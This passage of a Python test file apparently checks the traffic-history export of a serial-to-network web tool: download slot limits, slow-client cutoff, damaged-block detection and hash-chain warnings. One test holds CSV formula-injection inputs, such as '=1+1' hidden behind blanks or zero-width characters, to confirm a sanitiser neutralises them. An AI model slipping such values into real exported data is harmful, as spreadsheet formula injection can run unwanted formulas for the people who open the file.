             "raw_path": raw.encode(), "query_string": query.encode(), "root_path": "",
             "headers": hdrs, "client": ("127.0.0.1", 50000), "server": ("127.0.0.1", 8080)}
    gone = asyncio.Event()
    status = [0]

    async def receive():
        if not status[0] and not gone.is_set():
            gone.set()
            return {"type": "http.request", "body": b"", "more_body": False}
        await asyncio.Event().wait()   # (the client never says it went: cancel the task)

    async def send(msg):
        if msg["type"] == "http.response.start":
            status[0] = msg["status"]
        elif msg["type"] == "http.response.body" and msg.get("body"):
            await on_body(msg)

    try:
        await a.app(scope, receive, send)
        return status[0], None
    except Exception as e:  # (a download broken off)
        return status[0], e


def test_download_places(a, view_cookie):
    """N3: viewers' session lists have places of their own (two stuck viewers leave the
    operators' downloads alone), one download place is kept for operators and admins, and
    a client that takes less than SLOW_RATE for SLOW_WINDOW_S is broken off (its place
    given back)."""
    calls = hroutes.calls_of(a.state)
    base = f"/api/v1/history/{data.MAPPING_KEY}/export"
    ui_base = f"/api/history/{data.MAPPING_KEY}/export"

    async def stuck_viewers():
        gate = asyncio.Event()

        async def hold(msg):
            await gate.wait()
        held = [asyncio.ensure_future(stream(a, base + "?format=sessions-csv",
                                             {"Authorization": f"Bearer {T['viewer']}"}, hold)),
                asyncio.ensure_future(stream(a, ui_base + "?format=sessions-csv",
                                             {"Cookie": view_cookie}, hold))]
        for _ in range(100):
            if calls.work.held("list") == 2:
                break
            await asyncio.sleep(0.02)
        assert calls.work.held("list") == 2, calls.work.held("list")
        t0 = time.perf_counter()
        third = await get(a, base + "?format=sessions-csv", T["viewer"])
        busy_after = time.perf_counter() - t0
        op = await get(a, base + "?format=text", T["operator"])
        lists = calls.work.held("list")
        for t in held:
            t.cancel()
        for t in held:
            try:
                await t
            except asyncio.CancelledError:
                pass
        return third[0], busy_after, op[0], lists

    third, busy_after, op, lists = a.loop.run_until_complete(stuck_viewers())
    assert third == 429 and busy_after >= hroutes.SLOT_WAIT_S - 0.2, (third, busy_after)
    assert op == 200 and lists == 2, (op, lists)
    assert calls.work.held("list") == 0 and calls.work.held("download") == 0, "given back"

    w = hroutes.Work()

    async def reserved():
        for n in range(hroutes.ALL_DOWNLOADS - hroutes.DOWNLOADS_RESERVED):
            assert await w.enter("download", f"collector{n}", wait_s=0.05)
        assert not await w.enter("download", "collector9", wait_s=0.05), "kept for operators"
        assert await w.enter("download", "op", wait_s=0.05, privileged=True)
        assert not await w.enter("download", "admin", wait_s=0.05, privileged=True)
    asyncio.run(reserved())
    w.close()

    big = "m-a000000000b3"   # (a download of many pieces)
    st = new_store(a.state.history.folder, big)
    sid = st.open_session("raw", "10.0.0.5:1", "x", "operator")
    rng = random.Random(3)
    for _ in range(300):
        st.to_device(sid, rng.randbytes(4096))
    st.close_session(sid, "client-closed")
    st.close()
    saved = hroutes.SLOW_RATE, hroutes.SLOW_WINDOW_S
    hroutes.SLOW_RATE, hroutes.SLOW_WINDOW_S = 1024 * 1024, 0.5
    try:
        async def slow():
            async def crawl(msg):   # (64 KB in 0.3 s: about 200 KB/s, below 1 MB/s)
                await asyncio.sleep(0.3)
            t0 = time.perf_counter()
            got = await stream(a, f"/api/v1/history/{big}/export?format=text&content=both",
                               {"Authorization": f"Bearer {T['operator']}"}, crawl)
            return got, time.perf_counter() - t0
        (status, err), took = a.loop.run_until_complete(slow())
    finally:
        hroutes.SLOW_RATE, hroutes.SLOW_WINDOW_S = saved
    assert status == 200 and isinstance(err, hroutes.SlowClient), (status, err)
    assert took < 5 and calls.work.held("download") == 0, (took, calls.work.held("download"))
    assert any("broken off (SlowClient" in line for line in a.lines), a.lines[-5:]
    print(f"N3: viewers' session lists in their own places (a third one 429 after "
          f"{busy_after:.1f} s, the operator's download 200), a place kept for operators, a "
          f"crawling client broken off after {took:.1f} s, places given back  OK")


def test_refused_download_stays(a, admin):
    """N5: the History tab asks HEAD before a download and says a refusal itself."""
    root = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "ser2netweb", "web")
    with open(os.path.join(root, "static", "history.js"), encoding="utf-8") as fh:
        js = fh.read()
    part = js[js.index("History.prototype.download"):]
    part = part[:part.index("History.prototype.", 10)]
    assert 'this.api("HEAD", path)' in part and "window.location.href" in part
    assert part.index('this.api("HEAD", path)') < part.index("window.location.href")
    assert 'self.t("busy")' in part and 'self.t("no_room")' in part
    st, page, _ = tw.ui(a, admin, "GET", f"/history/{data.MAPPING_KEY}")
    import html
    texts = json.loads(html.unescape(page.split('data-texts="', 1)[1].split('"', 1)[0]))
    assert texts["busy"] and texts["no_room"]
    status, h, body = a.call("HEAD", f"/api/history/{data.MAPPING_KEY}/export?format=blf",
                             headers={"Cookie": admin})
    assert status in (400, 501), status   # (BLF is not for a mapping: HEAD says so)
    print("N5: a download asks HEAD first; busy, no room and refusals are said on the tab  OK")


def test_damaged_open_block_and_narrow_scan():
    """N6: a session list of a line whose segment being written has a block that can't be
    read fails (ExportError) instead of ending without its sessions. N7: a session filter
    reads only the blocks in the session's record range."""
    tmp = tempfile.mkdtemp(prefix="s2n-bounds-")
    try:
        key = "m-a000000000b6"
        st = new_store(tmp, key)
        early = st.open_session("raw", "10.0.0.5:1", "x", "operator")
        st.to_device(early, b"hello")
        st.close_session(early, "client-closed")
        st.flush().result()
        for i in range(400):
            st.from_device(b"%05d " % i * 20)
            if i % 4 == 3:
                st.flush().result()   # (100 blocks of the device side alone)
        late = st.open_session("raw", "10.0.0.6:1", "y", "operator")
        st.close_session(late, "client-closed")
        st.flush().result()
        folder = os.path.join(tmp, key)
        r = HistoryReader(folder)
        read = []
        real = r._events_of
        r._events_of = lambda info, ref: (read.append(ref.first_no), real(info, ref))[1]
        everything = b"".join(hx.iter_export(r, "text"))
        n_all = len(set(read))
        read.clear()
        one = b"".join(hx.iter_export(r, "text", filters={"session": early})).decode()
        assert "hello".encode().hex(" ") in one and len(set(read)) <= 2, (len(set(read)), n_all)
        assert n_all > 50 and everything
        r.close()
        # a block of the open segment that can't be read once listed (changed or gone under
        # the reader): the session list fails
        r = HistoryReader(folder)
        info = r.segments()[-1]
        assert not info.closed and len(info.blocks) > 3
        from ser2netweb.history.segment import BLOCK_HEAD_LEN
        ref = info.blocks[1]
        with open(os.path.join(folder, info.name), "r+b") as fh:
            fh.seek(ref.offset + BLOCK_HEAD_LEN + ref.comp_len // 2)
            b = fh.read(1)
            fh.seek(-1, os.SEEK_CUR)
            fh.write(bytes([b[0] ^ 0xFF]))
        for fmt in ("sessions-csv", "sessions-json"):
            try:
                b"".join(hx.iter_export(r, fmt))
                raise AssertionError(f"{fmt}: a damaged block of the open segment fails it")
            except hx.ExportError as e:
                assert "can't be read on" in str(e), e
        r.close()
        st.close()
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print(f"N6 N7: a damaged block of the segment being written fails a session list; a "
          f"session filter read 2 blocks of {n_all}  OK")


def test_broken_said_once_csv_blanks_tr(a):
    """N8: a broken chain is logged and sent once per change, however often somebody
    checks. N9: a formula after blanks or zero-width characters is neutralised. N10: the
    Turkish tags."""
    calls = hroutes.calls_of(a.state)
    results = [{"status": "broken", "broken_at": 3, "problem": "changed"}]
    sent = []
    real_verify = a.state.history.verify
    notifier = getattr(a.state, "notifier", None)
    real_emit = notifier.emit if notifier is not None else None

    async def verify(key, executor=None, **_kw):
        return dict(results[0])
    a.state.history.verify = verify
    if notifier is not None:
        notifier.emit = lambda event, *args, **kw: sent.append(event)
    saved = hroutes.VERIFY_FRESH_S
    hroutes.VERIFY_FRESH_S = 0
    try:
        def check():
            st_, doc, _ = tw.api(a, "GET", f"/api/v1/history/{data.MAPPING_KEY}/verify",
                                 T["viewer"])
            assert st_ == 200, (st_, doc)

        def warnings():
            return sum(1 for line in a.lines if "hash chain is broken" in line)
        before = warnings()
        for _ in range(3):
            check()
        assert warnings() - before == 1, warnings() - before
        results[0] = {"status": "broken", "broken_at": 4, "problem": "removed"}
        check()
        check()
        assert warnings() - before == 2
        results[0] = {"status": "verified"}
        check()
        results[0] = {"status": "broken", "broken_at": 4, "problem": "removed"}
        check()
        assert warnings() - before == 3
        if notifier is not None:
            assert sent.count("history_broken") == 3, sent
    finally:
        hroutes.VERIFY_FRESH_S = saved
        a.state.history.verify = real_verify
        if notifier is not None:
            notifier.emit = real_emit
        calls._noted.clear()
    for v in (" =1+1", "\u00a0=1+1", "\u200b=1+1", " \u200b -2+3", "\u3000@SUM(1)",
              "\ufeff+1"):
        assert hx.csv_cell(v).startswith("'"), repr(v)
    assert hx.csv_cell("  ok") == "  ok" and hx.csv_cell("a=1") == "a=1"
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "ser2netweb",
                        "locale", "tr.json")
    with open(path, encoding="utf-8") as fh:
        tr = json.load(fh)
    assert tr["API token"] == "API token" and tr["cluster node"] == "küme düğümü"
    print("N8 N9 N10: a broken chain said once per change; formulas after blanks "
          "neutralised; the Turkish tags  OK")


if __name__ == "__main__":
    test_download_memory()
    test_viewer_page_holds_no_payloads()
    test_damaged_open_block_and_narrow_scan()
    test_csv_and_text_safety()
    test_session_lookups_follow_the_ring()
    test_pcapng_comments()
    test_gap_baseline_and_close_thread()
    with App(tw.config()) as a:
        tw.fill(a)
        admin = tw.sign_in(a, "admin")
        test_probes_head_meta(a)
        test_follow_and_confirm(a, admin)
        test_reads_do_not_flush(a)
        test_loop_stays_free(a)
        test_pool_flood(a)
        test_download_places(a, tw.sign_in(a, "view"))
        test_refused_download_stays(a, admin)
        test_broken_said_once_csv_blanks_tr(a)
    with App(tw.config()) as a:
        test_blf_bounds(a)
    print("\nPASS: the traffic history's reads and downloads are bounded")
